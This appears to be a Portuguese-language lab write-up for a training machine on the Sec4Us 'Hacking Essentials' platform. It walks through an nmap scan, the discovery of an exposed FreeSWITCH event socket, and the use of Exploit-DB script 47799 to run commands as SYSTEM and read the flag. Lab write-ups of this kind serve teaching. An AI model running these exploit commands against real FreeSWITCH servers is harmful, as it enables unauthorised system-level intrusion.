# Maq174 - Windows 10 — Hacking Essentials

- **Plataforma:** Hacking Essentials (Sec4Us)
- **Categoria:** Hacking Nível Fácil
- **Alvo:** `192.168.10.174`
- **Data:** 22/01/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Executei o `nmap`:

```bash
nmap -sSV 192.168.10.174
```

```text
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-22 17:18 -0300
Nmap scan report for 192.168.10.174
PORT     STATE SERVICE          VERSION
135/tcp  open  msrpc            Microsoft Windows RPC
139/tcp  open  netbios-ssn      Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds?
3389/tcp open  ms-wbt-server    Microsoft Terminal Services
8021/tcp open  freeswitch-event FreeSWITCH mod_event_socket
Service Info: OS: Windows
```

## 2. Pesquisa e Exploração (FreeSWITCH Command Execution)

Pesquisei exploits para o serviço **FreeSWITCH** (porta `8021`):

```bash
searchsploit freeswitch
```

```text
FreeSWITCH - Event Socket Command Execution (Metasploit) | multiple/remote/47698.rb
FreeSWITCH 1.10.1 - Command Execution                    | windows/remote/47799.txt
```

Para aprender e seguir o método mostrado em aula, optei pelo script Python manual (`47799.txt`):

```bash
searchsploit -m 47799.txt
python3 47799.txt 192.168.10.174 "whoami"
```

Os comandos eram executados diretamente como `NT AUTHORITY\SYSTEM`.

## 3. Captura da Flag

Sem necessidade de abrir uma sessão interativa ou criar usuários, localizei e li a flag diretamente pelo script:

```bash
python3 47799.txt 192.168.10.174 "dir C:\flag* /s /b"
# c:\Users\win10\Desktop\flag.txt.txt

python3 47799.txt 192.168.10.174 "type c:\Users\win10\Desktop\flag.txt.txt"
```

- **Flag:** `<FLAG_REDACTED>`
